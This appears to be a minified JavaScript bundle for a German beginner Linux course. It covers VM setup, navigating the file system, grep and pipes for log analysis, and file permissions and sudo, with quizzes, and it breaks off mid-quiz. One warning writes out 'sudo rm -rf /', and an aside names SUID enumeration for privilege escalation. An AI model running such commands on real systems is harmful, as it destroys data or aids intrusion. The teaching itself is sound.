import{a as n,o as s,w as r,t as i,n as t,d as e}from"./blocks-DxhuarFu.js";import"./i18n-D2J1CDvC.js";const a=[{id:"linux-vm",level:"linux",icon:"🖥️",color:"#ffd166",minutes:15,title:"Ubuntu in einer virtuellen Maschine",summary:"Ein eigenes Linux zum Ausprobieren: sicher abgeschottet in einer VM, mit Snapshot als Rückgängig-Knopf.",body:`
<h2 id="why-vm">Warum eine virtuelle Maschine?</h2>
<p>Eine <strong>virtuelle Maschine (VM)</strong> ist ein Computer, der als Programm auf deinem echten Computer läuft. Ein <strong>Hypervisor</strong> (z. B. VirtualBox oder UTM) gibt ihr ein Stück deines Arbeitsspeichers, ein paar CPU-Kerne und eine große Datei als „Festplatte“. Darin installierst du ein komplettes Betriebssystem, hier <strong>Ubuntu Linux</strong>.</p>
<ul>
<li><strong>Sicher:</strong> Was du in der VM kaputt machst, bleibt in der VM. Dein Windows oder macOS merkt davon nichts.</li>
<li><strong>Snapshots:</strong> Du kannst den Zustand einfrieren und später mit einem Klick zurückspringen.</li>
<li><strong>Realistisch:</strong> Server im Internet laufen fast immer auf Linux und fast immer virtualisiert. Du übst also genau das, was in echt läuft.</li>
</ul>
${n("Die VM ist ein Sandkasten im Garten: Du kannst darin buddeln, bauen und alles umwerfen, ohne dass der Rasen drumherum etwas abbekommt. Und mit dem Snapshot hast du ein Foto vom Sandkasten, mit dem du alles wieder herzaubern kannst.")}

<h2 id="install">Ubuntu installieren</h2>
<p>Wähle dein System. Die Anleitung passt sich an, deine Wahl gilt dann in allen Lektionen.</p>
${s({win:`<p>Du brauchst <a href="https://www.virtualbox.org/wiki/Downloads" target="_blank" rel="noopener">VirtualBox</a> (kostenlos) und das <a href="https://ubuntu.com/download/desktop" target="_blank" rel="noopener">Ubuntu Desktop 24.04 LTS</a>-Abbild (eine <code>.iso</code>-Datei, ca. 6 GB).</p>
<ol><li>VirtualBox installieren und starten.</li><li><b>Neu</b> → Name „ubuntu“, das ISO auswählen. Den Haken „Unbeaufsichtigte Installation überspringen“ kannst du setzen, wenn du die Installation selbst sehen willst.</li><li>Arbeitsspeicher <b>4096 MB</b>, <b>2 CPUs</b>, Festplatte <b>25 GB</b>.</li><li>Starten und dem Ubuntu-Installer folgen (Sprache, Tastatur, „Ubuntu installieren“, Benutzer anlegen).</li></ol>`,mac:`<p>Auf Macs mit <b>Apple-Chip (M1–M4)</b> läuft VirtualBox kaum. Nimm <a href="https://mac.getutm.app/" target="_blank" rel="noopener">UTM</a> (kostenlos) und <a href="https://ubuntu.com/download/server/arm" target="_blank" rel="noopener">Ubuntu Server für ARM</a> (Datei endet auf <code>arm64.iso</code>).</p>
<ol><li>UTM installieren und öffnen → <b>Neue virtuelle Maschine</b> → <b>Virtualisieren</b> → <b>Linux</b>.</li><li>Das ARM-ISO auswählen, <b>4096 MB</b> RAM, <b>2 Kerne</b>, <b>25 GB</b> Speicher.</li><li>Starten → „Try or Install Ubuntu Server“ → dem Installer folgen, bei „OpenSSH server“ den Haken setzen.</li><li>Nach dem Neustart das ISO in UTM auswerfen (CD-Symbol), sonst startet der Installer wieder.</li></ol>
<p>Ubuntu Server hat keine grafische Oberfläche, nur das Terminal. Genau das wollen wir lernen. Auf einem <b>älteren Intel-Mac</b> funktioniert auch der Windows-Weg mit VirtualBox.</p>`,linux:`<p>Unter Linux ist es am einfachsten mit <b>GNOME Boxes</b>:</p>
<pre class="code"><span class="k">$</span> sudo apt install gnome-boxes    <span class="c"># Fedora: sudo dnf install gnome-boxes</span></pre>
<ol><li>Boxes öffnen → <b>+</b> → „Betriebssystem-Download“ → <b>Ubuntu 24.04 LTS</b> wählen.</li><li>Bei den Ressourcen <b>4 GB</b> RAM und <b>25 GB</b> Speicher einstellen.</li><li>Starten und dem Ubuntu-Installer folgen.</li></ol>
<p>Profis nehmen später oft <code>virt-manager</code> (KVM), das kann mehr.</p>`})}
${r("Startet die VM nicht und meldet etwas wie „VT-x/AMD-V nicht verfügbar“? Dann ist die Virtualisierung im BIOS/UEFI deines PCs ausgeschaltet. Sie heißt dort meist „Intel Virtualization Technology“ oder „SVM Mode“.")}

<h2 id="checklist">Deine Checkliste</h2>
<p>Hak ab, was du am Computer erledigt hast. Der Fortschritt wird gespeichert.</p>
${i("vm",["Hypervisor installiert (VirtualBox, UTM oder Boxes)","Ubuntu-ISO heruntergeladen","VM mit 4 GB RAM und 25 GB Speicher angelegt","Ubuntu installiert und eingeloggt","Im Terminal <code>uname -a</code> eingegeben – da steht „Linux“"])}

<h2 id="first">Die ersten Befehle</h2>
<p>Öffne das Terminal (Ubuntu Desktop: <kbd>Strg</kbd>+<kbd>Alt</kbd>+<kbd>T</kbd>, Server: du bist schon drin) und bring das System auf den neuesten Stand:</p>
<pre class="code"><span class="k">$</span> sudo apt update      <span class="c"># Liste der verfügbaren Pakete holen</span>
<span class="k">$</span> sudo apt upgrade     <span class="c"># alles aktualisieren</span>
<span class="k">$</span> whoami               <span class="c"># wer bin ich?</span>
<span class="k">$</span> ip -br addr          <span class="c"># welche IP hat die VM?</span></pre>
${t("<code>sudo</code> heißt „tu das als Administrator“. Ubuntu fragt dann nach <em>deinem</em> Passwort. Beim Tippen siehst du keine Sternchen – das ist Absicht.")}
<p>Mach jetzt deinen ersten <strong>Snapshot</strong> (VirtualBox: <em>Sicherungspunkte</em> → <em>Erstellen</em>; UTM: rechte Maustaste auf die VM). Nenne ihn „frisch installiert“. Ab jetzt darfst du alles kaputtmachen.</p>
${i("vm-first",["<code>sudo apt update && sudo apt upgrade</code> ausgeführt","Snapshot „frisch installiert“ angelegt"])}

${e("Netzwerk der VM: NAT oder Brücke?",`
<p>Standardmäßig hängt die VM hinter einem <strong>NAT</strong> des Hypervisors: Sie kommt ins Internet, ist aber von deinem Heimnetz aus nicht direkt erreichbar – genau wie dein Laptop hinter dem Router (mehr dazu später im Pfad „Netzwerke“, Lektion „NAT, Firewalls &amp; Sicherheit“). Für ein Übungslabor ist das ideal.</p>
<p>Mit <strong>Netzwerkbrücke</strong> (Bridged) bekommt die VM eine eigene IP aus deinem Heimnetz und ist für alle Geräte dort sichtbar. Nützlich für Server-Tests, aber angreifbarer. Für verwundbare Übungs-Apps wie den Juice Shop bleibst du bei NAT oder „Host-only“.</p>`)}
${e("Alternativen: WSL, Multipass, Cloud",`
<p><strong>Windows</strong> bringt mit <code>wsl --install</code> (PowerShell als Administrator) ein Ubuntu mit, das ohne Fenster-VM direkt neben Windows läuft. Super zum Üben der Shell, aber weniger abgeschottet.</p>
<p><strong>Multipass</strong> (von Canonical) startet Ubuntu-VMs mit einem Befehl: <code>multipass launch --name lab</code>. Und in der <strong>Cloud</strong> (mehr dazu später im Pfad „Netzwerke“) mietest du eine Linux-VM für ein paar Cent pro Stunde.</p>`)}
`,checks:[{after:"why-vm",q:"Was passiert mit deinem echten Computer, wenn du in der VM aus Versehen wichtige Dateien löschst?",a:["Nichts, die VM ist abgeschottet","Die Dateien fehlen auch auf dem echten Computer","Der Computer startet nicht mehr"],c:0,why:"Die VM hat ihre eigene virtuelle Festplatte. Was darin passiert, bleibt darin."},{after:"install",q:"Welche Kombination passt zu einem Mac mit M2-Chip?",a:["UTM mit Ubuntu für ARM (arm64)","VirtualBox mit Ubuntu für amd64","GNOME Boxes"],c:0,why:"Apple-Chips sind ARM-Prozessoren. UTM virtualisiert ARM-Systeme schnell, ein amd64-ISO würde nur sehr langsam emuliert."},{after:"first",q:"Wozu dient ein Snapshot?",a:["Er speichert einen Zustand der VM, zu dem du zurückkehren kannst","Er macht ein Bildschirmfoto","Er beschleunigt die VM"],c:0,why:"Ein Snapshot ist ein Rückgängig-Punkt für das ganze System."}],quiz:[{q:"Wie heißt das Programm, das virtuelle Maschinen ausführt?",a:["Hypervisor","Compiler","Router","Kernel-Modul"],c:0,why:"Ein Hypervisor (VirtualBox, UTM, KVM, Hyper-V) verteilt die echte Hardware auf die VMs."},{q:"Was bewirkt `sudo apt update`?",a:["Es installiert alle Updates","Es lädt die aktuelle Paketliste, installiert aber noch nichts","Es startet den Rechner neu","Es löscht alte Pakete"],c:1,why:"`update` holt nur die Liste. Installiert wird mit `apt upgrade`."},{q:"Die VM meldet „VT-x/AMD-V ist nicht verfügbar“. Was hilft?",a:["Mehr RAM zuweisen","Virtualisierung im BIOS/UEFI einschalten","Ein anderes ISO laden","Das WLAN neu starten"],c:1,why:"Hardware-Virtualisierung ist auf vielen PCs ab Werk deaktiviert und muss im BIOS/UEFI aktiviert werden."},{q:"Welche Netzwerkeinstellung ist für eine absichtlich verwundbare Übungs-App am sichersten?",a:["Netzwerkbrücke","NAT oder Host-only","Direkt ans Internet","Egal"],c:1,why:"Hinter NAT/Host-only ist die VM aus deinem Heimnetz nicht erreichbar, andere Geräte können sie also nicht angreifen."}]},{id:"linux-files",level:"linux",icon:"📂",color:"#ffd166",minutes:14,title:"Dateien & Ordner: cd, ls, find",summary:"Wie das Linux-Dateisystem aufgebaut ist und wie du dich darin bewegst, Dateien liest, anlegst und findest.",body:`
<h2 id="tree">Ein Baum mit einer Wurzel</h2>
<p>Windows hat Laufwerke (<code>C:\\</code>, <code>D:\\</code>). Linux hat genau <strong>einen</strong> Baum, der bei <code>/</code> beginnt, der „Wurzel“ (root). Alles hängt irgendwo darunter, auch USB-Sticks und zweite Festplatten.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Ordner</th><th>Was drin ist</th></tr>
<tr><td><code>/home/ada</code></td><td>Dein persönlicher Ordner (kurz <code>~</code>). Hier darfst du alles.</td></tr>
<tr><td><code>/etc</code></td><td>Einstellungen des Systems (Textdateien!)</td></tr>
<tr><td><code>/var/log</code></td><td>Logdateien: Was ist passiert, wer hat sich eingeloggt?</td></tr>
<tr><td><code>/usr/bin</code></td><td>Programme wie <code>ls</code> und <code>grep</code></td></tr>
<tr><td><code>/tmp</code></td><td>Temporäres, wird beim Neustart geleert</td></tr>
<tr><td><code>/root</code></td><td>Der Home-Ordner des Administrators</td></tr>
</table></div>
${n("Das Dateisystem ist ein Gebäude: <code>/</code> ist der Eingang, jeder Ordner ein Flur mit Türen. <code>pwd</code> sagt dir, in welchem Flur du stehst, <code>ls</code> zeigt die Türen, <code>cd</code> geht durch eine Tür.")}

<h2 id="paths">Pfade: absolut und relativ</h2>
<p>Ein <strong>absoluter Pfad</strong> beginnt mit <code>/</code> und funktioniert von überall: <code>/home/ada/notes.txt</code>. Ein <strong>relativer Pfad</strong> geht von deinem aktuellen Ordner aus: Stehst du in <code>/home/ada</code>, reicht <code>notes.txt</code>.</p>
<ul><li><code>.</code> = hier, <code>..</code> = eine Ebene höher</li><li><code>~</code> = dein Home-Ordner</li><li><code>cd -</code> = zurück zum vorherigen Ordner</li></ul>
<pre class="code"><span class="k">$</span> pwd                 <span class="c"># wo bin ich?</span>
<span class="c">/home/ada</span>
<span class="k">$</span> cd projects/website <span class="c"># relativ hinein</span>
<span class="k">$</span> cd ..               <span class="c"># eine Ebene hoch → /home/ada/projects</span>
<span class="k">$</span> cd /var/log         <span class="c"># absolut, von überall</span>
<span class="k">$</span> cd                  <span class="c"># ohne Ziel: nach Hause</span></pre>
${t("Drück <kbd>Tab</kbd>, um Namen zu ergänzen. Profis tippen fast nie einen Dateinamen ganz aus. Das spart Zeit und verhindert Tippfehler.")}

<h2 id="look">Schauen, lesen, anlegen</h2>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Befehl</th><th>Macht</th></tr>
<tr><td><code>ls</code>, <code>ls -l</code>, <code>ls -a</code></td><td>Inhalt zeigen; <code>-l</code> mit Details, <code>-a</code> auch versteckte Dateien (die mit Punkt beginnen)</td></tr>
<tr><td><code>cat datei</code></td><td>Datei komplett ausgeben</td></tr>
<tr><td><code>less datei</code></td><td>Lange Datei seitenweise lesen (<kbd>q</kbd> beendet)</td></tr>
<tr><td><code>head -n 5 datei</code> / <code>tail -n 5 datei</code></td><td>Die ersten / letzten Zeilen</td></tr>
<tr><td><code>mkdir ordner</code>, <code>touch datei</code></td><td>Ordner bzw. leere Datei anlegen</td></tr>
<tr><td><code>cp a b</code>, <code>mv a b</code></td><td>Kopieren, verschieben oder umbenennen</td></tr>
<tr><td><code>rm datei</code>, <code>rm -r ordner</code></td><td>Löschen – ohne Papierkorb!</td></tr>
</table></div>
${r("<code>rm</code> fragt nicht nach und kennt keinen Papierkorb. Und <code>sudo rm -rf /</code> löscht das ganze System. Lies jeden Befehl mit <code>rm</code> zweimal, bevor du <kbd>Enter</kbd> drückst – und sei misstrauisch, wenn dir jemand im Internet so einen Befehl empfiehlt.")}

<h2 id="find">Dateien finden</h2>
<p><code>find</code> durchsucht einen Ordner samt allen Unterordnern:</p>
<pre class="code"><span class="k">$</span> find ~ -name "*.txt"          <span class="c"># alle .txt-Dateien in deinem Home</span>
<span class="k">$</span> find /var/log -name "*.log"   <span class="c"># alle Logdateien</span>
<span class="k">$</span> find . -type d                <span class="c"># nur Ordner, ab hier</span></pre>
<p>Das Sternchen <code>*</code> heißt „beliebige Zeichen“. Setz das Muster in Anführungszeichen, sonst ersetzt die Shell das <code>*</code> schon vorher.</p>

<h2 id="try">Probier es aus</h2>
<p>Dieses Terminal simuliert ein Ubuntu mit Dateien. Löse die Missionen, auf dem Handy stehen sie unter dem Terminal. Mit <b>?</b> bekommst du einen Tipp.</p>
<div data-widget="shell" data-set="nav"></div>

${e("„Alles ist eine Datei“",`
<p>Unter Linux sind auch Geräte und Systeminfos Dateien. <code>/dev/sda</code> ist die erste Festplatte, <code>/proc/cpuinfo</code> beschreibt die CPU, <code>/proc/&lt;pid&gt;/</code> enthält Infos zu jedem laufenden Prozess. Deshalb funktionieren Werkzeuge wie <code>cat</code> und <code>grep</code> für fast alles.</p>
<pre class="code"><span class="k">$</span> cat /proc/cpuinfo | head
<span class="k">$</span> ls /dev</pre>`)}
${e("Hilfe finden: man und --help",`
<p>Fast jeder Befehl erklärt sich selbst: <code>ls --help</code> zeigt die Optionen kurz, <code>man ls</code> öffnet das ausführliche Handbuch (mit <kbd>/</kbd> suchen, <kbd>q</kbd> beenden). <code>tldr ls</code> (nach <code>sudo apt install tldr</code>) zeigt die wichtigsten Beispiele.</p>`)}
`,checks:[{after:"tree",q:"Wo liegen unter Linux die Einstellungen des Systems?",a:["/etc","/home","/tmp"],c:0,why:"/etc enthält die Konfiguration als Textdateien, z. B. /etc/hosts."},{after:"paths",q:"Du stehst in /home/ada/projects. Wohin führt `cd ..`?",a:["/home/ada","/home","/"],c:0,why:".. ist immer genau eine Ebene höher."},{after:"look",q:"Wie zeigst du auch versteckte Dateien wie .bashrc an?",a:["ls -a","ls -l","cat -a"],c:0,why:"Dateien, die mit einem Punkt beginnen, sind versteckt. -a (all) zeigt sie."},{after:"find",q:"Welcher Befehl findet alle .log-Dateien unter /var?",a:['find /var -name "*.log"',"ls /var *.log","grep /var .log"],c:0,why:"find durchsucht rekursiv; -name filtert nach dem Dateinamen-Muster."}],quiz:[{q:"Was ist der Unterschied zwischen `/var/log` und `var/log`?",a:["Keiner","Das erste ist absolut, das zweite relativ zum aktuellen Ordner","Das zweite ist schneller","Das erste braucht sudo"],c:1,why:"Ein führendes / bedeutet: ab der Wurzel. Ohne / geht es vom aktuellen Ordner aus."},{q:"Wofür steht `~`?",a:["Die Wurzel /","Den Home-Ordner des aktuellen Benutzers","Den vorherigen Ordner","Den Papierkorb"],c:1,why:"~ ist eine Abkürzung für /home/&lt;dein-name&gt;."},{q:"Was passiert nach `rm wichtig.txt`?",a:["Die Datei liegt im Papierkorb","Die Datei ist weg, es gibt keinen Papierkorb","Linux fragt nach","Nichts ohne sudo"],c:1,why:"rm löscht sofort. Deshalb: Snapshots und Backups!"},{q:"Welcher Befehl zeigt nur die letzten 20 Zeilen einer Logdatei?",a:["head -n 20 datei","tail -n 20 datei","cat -20 datei","less 20 datei"],c:1,why:"tail zeigt das Ende einer Datei, bei Logs stehen dort die neuesten Einträge."}]},{id:"linux-grep",level:"linux",icon:"🔎",color:"#ffd166",minutes:14,title:"grep & Pipes: Text durchsuchen",summary:"Logdateien durchsuchen, Befehle mit | verketten und so in Sekunden herausfinden, wer deinen Server angreift.",body:`
<h2 id="grep">grep: die Suchmaschine fürs Terminal</h2>
<p><code>grep MUSTER datei</code> zeigt jede Zeile, die das Muster enthält. Das ist das wichtigste Werkzeug, um in Logdateien und Konfigurationen etwas zu finden.</p>
<pre class="code"><span class="k">$</span> grep ERROR app.log
<span class="c">ERROR database timeout</span>
<span class="c">ERROR database timeout</span></pre>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Option</th><th>Bedeutung</th></tr>
<tr><td><code>-i</code></td><td>Groß-/Kleinschreibung egal</td></tr>
<tr><td><code>-n</code></td><td>Zeilennummern zeigen</td></tr>
<tr><td><code>-c</code></td><td>Nur zählen</td></tr>
<tr><td><code>-v</code></td><td>Umkehren: Zeilen <em>ohne</em> das Muster</td></tr>
<tr><td><code>-r</code></td><td>Ganzen Ordner durchsuchen</td></tr>
</table></div>

<h2 id="regex">Muster mit regulären Ausdrücken</h2>
<p>Das Muster darf ein <strong>regulärer Ausdruck</strong> sein, eine kleine Suchsprache:</p>
<ul>
<li><code>^Failed</code> – Zeile <em>beginnt</em> mit „Failed“</li>
<li><code>ssh2$</code> – Zeile <em>endet</em> mit „ssh2“</li>
<li><code>.</code> – ein beliebiges Zeichen, <code>.*</code> – beliebig viele</li>
<li><code>[0-9]+</code> – eine oder mehr Ziffern (mit <code>grep -E</code>)</li>
</ul>
<pre class="code"><span class="k">$</span> grep -E "from [0-9.]+ port 22" auth.log</pre>
${t("Setz Muster in Anführungszeichen, sobald sie Leerzeichen oder Sonderzeichen wie <code>*</code> enthalten.")}

<h2 id="pipes">Pipes: Befehle verketten</h2>
<p>Jeder Befehl hat einen Eingang (<em>stdin</em>) und einen Ausgang (<em>stdout</em>). Das Zeichen <code>|</code> (Pipe) steckt den Ausgang des einen in den Eingang des nächsten. So baust du aus kleinen Werkzeugen eine Maschine:</p>
<pre class="code"><span class="k">$</span> grep Failed auth.log | wc -l          <span class="c"># wie viele Fehlversuche?</span>
<span class="k">$</span> cat app.log | grep -i error | sort | uniq -c</pre>
${n("Pipes sind ein Fließband: Der erste Arbeiter (grep) sortiert die richtigen Teile aus, der zweite (sort) legt sie in Reihe, der dritte (uniq -c) zählt gleiche Teile. Jeder kann nur eine Sache – aber zusammen bauen sie ein Auto.")}
<div class="tbl-wrap"><table class="tbl">
<tr><th>Werkzeug</th><th>Macht</th></tr>
<tr><td><code>wc -l</code></td><td>Zeilen zählen</td></tr>
<tr><td><code>sort</code> (<code>-n</code>, <code>-r</code>)</td><td>Sortieren (numerisch, umgekehrt)</td></tr>
<tr><td><code>uniq -c</code></td><td>Gleiche Nachbarzeilen zusammenfassen und zählen (vorher sortieren!)</td></tr>
<tr><td><code>cut -d " " -f 3</code></td><td>Spalte 3 nehmen, Trennzeichen Leerzeichen</td></tr>
<tr><td><code>head</code> / <code>tail</code></td><td>Nur die ersten / letzten Zeilen</td></tr>
</table></div>

<h2 id="redirect">Umleiten in Dateien</h2>
<p><code>&gt;</code> schreibt die Ausgabe in eine Datei (überschreibt!), <code>&gt;&gt;</code> hängt an:</p>
<pre class="code"><span class="k">$</span> grep ERROR app.log &gt; errors.txt     <span class="c"># neu schreiben</span>
<span class="k">$</span> date &gt;&gt; errors.txt                  <span class="c"># unten anhängen</span></pre>

<h2 id="attack">Praxis: Wer greift deinen Server an?</h2>
<p>Jeder Server im Internet wird ständig von Bots angeklopft, die SSH-Passwörter raten. Die Fehlversuche stehen in <code>/var/log/auth.log</code>. Eine Zeile sieht so aus:</p>
<pre class="code"><span class="c">Dec  3 09:12:01 ubuntu sshd[812]: Failed password for root from 203.0.113.9 port 51022 ssh2</span></pre>
<p>Die IP ist das 12. Wort (das doppelte Leerzeichen nach „Dec“ zählt als leeres Feld mit). Also:</p>
<pre class="code"><span class="k">$</span> sudo grep Failed /var/log/auth.log | cut -d " " -f 12 | sort | uniq -c | sort -rn
<span class="c">      5 203.0.113.9</span>
<span class="c">      2 198.51.100.4</span></pre>
<p>Eine Zeile Befehl, und du siehst die Top-Angreifer. Genau so arbeiten Admins und Security-Analysten jeden Tag. Probier es selbst:</p>
<div data-widget="shell" data-set="grep"></div>

${e("stderr und 2>&1",`
<p>Neben stdout hat jeder Befehl einen zweiten Ausgang für Fehlermeldungen: <strong>stderr</strong>. <code>&gt;</code> leitet nur stdout um. Fehler landen weiter auf dem Bildschirm, was meistens praktisch ist.</p>
<pre class="code"><span class="k">$</span> find / -name "*.conf" 2&gt;/dev/null     <span class="c"># Fehler ("Permission denied") wegwerfen</span>
<span class="k">$</span> ./backup.sh &gt; log.txt 2&gt;&amp;1          <span class="c"># beides in eine Datei</span></pre>`)}
${e("awk und sed in 60 Sekunden",`
<p><code>awk</code> ist eine Mini-Programmiersprache für Spalten: <code>awk '{print $1}' access.log</code> gibt die erste Spalte aus und kommt besser mit mehreren Leerzeichen klar als cut. <code>sed</code> ersetzt Text: <code>sed 's/http:/https:/g' links.txt</code>. Mit grep, sort, uniq, cut, awk und sed kannst du fast jede Logdatei auswerten.</p>`)}
`,checks:[{after:"grep",q:"Welche Option zählt nur die Treffer, statt sie zu zeigen?",a:["grep -c","grep -v","grep -n"],c:0,why:"-c steht für count."},{after:"regex",q:"Welches Muster findet Zeilen, die mit „Failed“ beginnen?",a:["^Failed","Failed$","*Failed"],c:0,why:"^ steht für den Zeilenanfang, $ für das Zeilenende."},{after:"pipes",q:"Warum steht vor `uniq -c` fast immer `sort`?",a:["uniq fasst nur direkt aufeinanderfolgende gleiche Zeilen zusammen","sort macht es schneller","uniq funktioniert sonst nur mit Zahlen"],c:0,why:"Erst durch Sortieren liegen gleiche Zeilen nebeneinander und werden korrekt gezählt."},{after:"redirect",q:"Was passiert mit dem alten Inhalt bei `echo hi > notiz.txt`?",a:["Er wird überschrieben","hi wird angehängt","Es gibt einen Fehler"],c:0,why:"Ein > überschreibt, zwei >> hängen an."}],quiz:[{q:'Was macht `grep -v "^#" config.txt`?',a:["Zeigt nur Kommentarzeilen","Zeigt alle Zeilen, die nicht mit # beginnen","Löscht Kommentare aus der Datei","Zählt Kommentare"],c:1,why:"-v kehrt die Suche um, ^# heißt „beginnt mit #“. So siehst du nur die echten Einstellungen."},{q:"Was macht das Zeichen `|`?",a:["Es trennt zwei unabhängige Befehle","Es leitet die Ausgabe des linken Befehls in den rechten","Es schreibt in eine Datei","Es startet Befehle parallel im Hintergrund"],c:1,why:"Die Pipe verbindet stdout des einen mit stdin des nächsten Befehls."},{q:"Welche Pipeline zeigt die häufigsten Zeilen zuerst?",a:["sort | uniq -c | sort -rn","uniq -c | sort","sort -rn | uniq","wc -l | sort"],c:0,why:"Sortieren, gleiche Zeilen zählen, dann numerisch absteigend sortieren."},{q:"Warum braucht `grep Failed /var/log/auth.log` unter Ubuntu meist sudo?",a:["grep ist ein Admin-Befehl","auth.log ist nur für root und die Gruppe adm lesbar","Logdateien sind verschlüsselt","Braucht es nie"],c:1,why:"Login-Logs sind sensibel und deshalb geschützt. Mehr dazu in der nächsten Lektion über Rechte."}]},{id:"linux-perms",level:"linux",icon:"🔐",color:"#ffd166",minutes:14,title:"Rechte, Benutzer & sudo",summary:"rwx verstehen, chmod sicher benutzen und warum man nicht ständig als root arbeitet.",body:`
<h2 id="users">Benutzer und Gruppen</h2>
<p>Linux ist ein Mehrbenutzer-System. Jede Datei gehört einem <strong>Benutzer</strong> und einer <strong>Gruppe</strong>. Der Superuser heißt <strong>root</strong> und darf alles. Du bist ein normaler Benutzer, der sich per <code>sudo</code> kurz root-Rechte leihen kann, wenn er in der Gruppe <code>sudo</code> ist.</p>
<pre class="code"><span class="k">$</span> id
<span class="c">uid=1000(ada) gid=1000(ada) groups=1000(ada),27(sudo)</span></pre>

<h2 id="rwx">rwx lesen</h2>
<p><code>ls -l</code> zeigt vor jeder Datei zehn Zeichen:</p>
<pre class="code"><span class="c">-rwxr-x---  1 ada  devs  512  backup.sh</span>
<span class="c"> └┬┘└┬┘└┬┘</span>
<span class="c">  │  │  └── alle anderen (o): ---  nichts</span>
<span class="c">  │  └───── Gruppe devs (g):   r-x  lesen, ausführen</span>
<span class="c">  └──────── Besitzerin ada (u): rwx  lesen, schreiben, ausführen</span></pre>
<p>Das erste Zeichen ist der Typ: <code>-</code> Datei, <code>d</code> Ordner. Danach folgen drei Dreiergruppen. <strong>r</strong> = lesen, <strong>w</strong> = schreiben, <strong>x</strong> = ausführen. Bei Ordnern heißt <strong>x</strong> „hineingehen dürfen“.</p>
${n("Stell dir eine Wohnung vor: Du (u) hast alle Schlüssel. Deine Mitbewohner (g) dürfen in die Küche, aber nicht in dein Tagebuch. Besucher (o) dürfen nur klingeln.")}

<h2 id="chmod">chmod: Rechte ändern</h2>
<p>Zwei Schreibweisen, gleiches Ergebnis:</p>
<pre class="code"><span class="k">$</span> chmod u+x backup.sh     <span class="c"># Besitzer darf ausführen</span>
<span class="k">$</span> chmod go-w notes.txt    <span class="c"># Gruppe und andere dürfen nicht mehr schreiben</span>
<span class="k">$</span> chmod 600 diary.txt     <span class="c"># nur ich: lesen + schreiben</span>
<span class="k">$</span> chmod 755 script.sh     <span class="c"># ich alles, die anderen lesen + ausführen</span></pre>
<p>Die Zahlen sind Summen: <strong>r = 4</strong>, <strong>w = 2</strong>, <strong>x = 1</strong>. Also 7 = rwx, 6 = rw-, 5 = r-x, 4 = r--, 0 = ---. Drei Ziffern für u, g, o.</p>
<div class="tbl-wrap"><table class="tbl">
<tr><th>Zahl</th><th>Rechte</th><th>Typisch für</th></tr>
<tr><td><code>644</code></td><td>rw-r--r--</td><td>normale Dateien</td></tr>
<tr><td><code>600</code></td><td>rw-------</td><td>private Dateien, SSH-Schlüssel</td></tr>
<tr><td><code>755</code></td><td>rwxr-xr-x</td><td>Skripte und Ordner</td></tr>
<tr><td><code>777</code></td><td>rwxrwxrwx</td><td>fast nie – jeder darf alles!</td></tr>
</table></div>
${r("„Permission denied? Einfach <code>chmod 777</code>!“ ist einer der gefährlichsten Ratschläge im Internet. Damit darf jeder Prozess die Datei ändern – auch ein Angreifer, der über eine Web-Lücke in einen anderen Dienst gekommen ist.")}

<h2 id="sudo">root und sudo</h2>
<p>Mit <code>sudo befehl</code> läuft genau <em>ein</em> Befehl als root. Danach bist du wieder du. Das folgt dem <strong>Prinzip der minimalen Rechte</strong>: Jeder Prozess bekommt nur so viel Macht, wie er gerade braucht. Klickst du als root auf einen bösartigen Link oder vertippst dich, ist sofort das ganze System betroffen.</p>
<pre class="code"><span class="k">$</span> apt install htop
<span class="c">E: Unable to acquire the dpkg frontend lock, are you root?</span>
<span class="k">$</span> sudo apt install htop   <span class="c"># fragt nach deinem Passwort</span></pre>
${t("Jede sudo-Nutzung wird protokolliert – in <code>/var/log/auth.log</code>. Admins sehen also, wer wann was als root gemacht hat.")}

<h2 id="try">Probier es aus</h2>
<div data-widget="shell" data-set="perms"></div>

${e("SUID: wenn Programme als root laufen",`
<p>Manche Programme brauchen kurz root-Rechte, auch wenn ein normaler Benutzer sie startet, z. B. <code>passwd</code> (schreibt in /etc/shadow). Dafür gibt es das <strong>SUID-Bit</strong>: <code>-rwsr-xr-x</code> (ein <b>s</b> statt <b>x</b>). Hat so ein Programm eine Lücke, wird der Angreifer root – das ist ein klassischer Weg zur <em>Privilege Escalation</em>. Pentester suchen deshalb zuerst mit <code>find / -perm -4000 2&gt;/dev/null</code> nach SUID-Dateien.</p>`)}
${e("Wer darf sudo? /etc/sudoers",`
<p>Die Regeln stehen in <code>/etc/sudoers</code> (nur mit <code>sudo visudo</code> bearbeiten, das prüft die Syntax). Eine Zeile wie <code>%sudo ALL=(ALL:ALL) ALL</code> heißt: Mitglieder der Gruppe sudo dürfen alles. Man kann es auch eng fassen, etwa dass ein Benutzer nur <code>systemctl restart nginx</code> darf.</p>`)}
`,checks:[{after:"users",q:"Wie heißt unter Linux der Benutzer, der alles darf?",a:["root","admin","sudo"],c:0,why:"root hat die Benutzer-ID 0. sudo ist der Befehl, mit dem man sich seine Rechte leiht."},{after:"rwx",q:"Was bedeutet r-x für die Gruppe?",a:["Lesen und ausführen, aber nicht schreiben","Nur schreiben","Gar nichts"],c:0,why:"r = lesen, - = kein Schreiben, x = ausführen."},{after:"chmod",q:"Was ergibt `chmod 640 datei`?",a:["rw-r-----","rwxr-----","rw-rw-r--"],c:0,why:"6 = 4+2 = rw-, 4 = r--, 0 = ---."},{after:"sudo",q:"Warum arbeitet man nicht dauerhaft als root?",a:["Fehler und Schadsoftware hätten sofort volle Macht über das System","root ist langsamer","root hat kein Internet"],c:0,why:"Prinzip der minimalen Rechte: nur so viel Macht wie gerade nötig."}],quiz:[{q:"Ein Skript lässt sich mit `./run.sh` nicht starten: „Permission denied“. Was ist die richtige Lösung?",a:["sudo chmod 777 run.sh","chmod u+x run.sh","rm run.sh","sudo ./run.sh"],c:1,why:"Es fehlt nur das Ausführen-Recht für dich. 777 gäbe allen alles, sudo wäre unnötig viel Macht."},{q:"Welche Rechte sollte ein privater SSH-Schlüssel haben?",a:["777","755","644","600"],c:3,why:"Nur du darfst ihn lesen. SSH verweigert sogar den Dienst, wenn der Schlüssel für andere lesbar ist."},{q:"Was bedeutet das x bei einem Ordner?",a:["Man darf hineinwechseln (cd)","Man darf ihn löschen","Er ist versteckt","Er ist ein Programm"],c:0,why:"Bei Ordnern regelt x den Zutritt, r das Auflisten des Inhalts."},{q:"Wo wird festgehalten, wer sudo benutzt hat?",a:["Nirgends","/var/log/auth.log","/etc/hosts","~/.bashrc"],c:1,why:"sudo protokolliert jeden Aufruf mit Benutzer, Ordner und 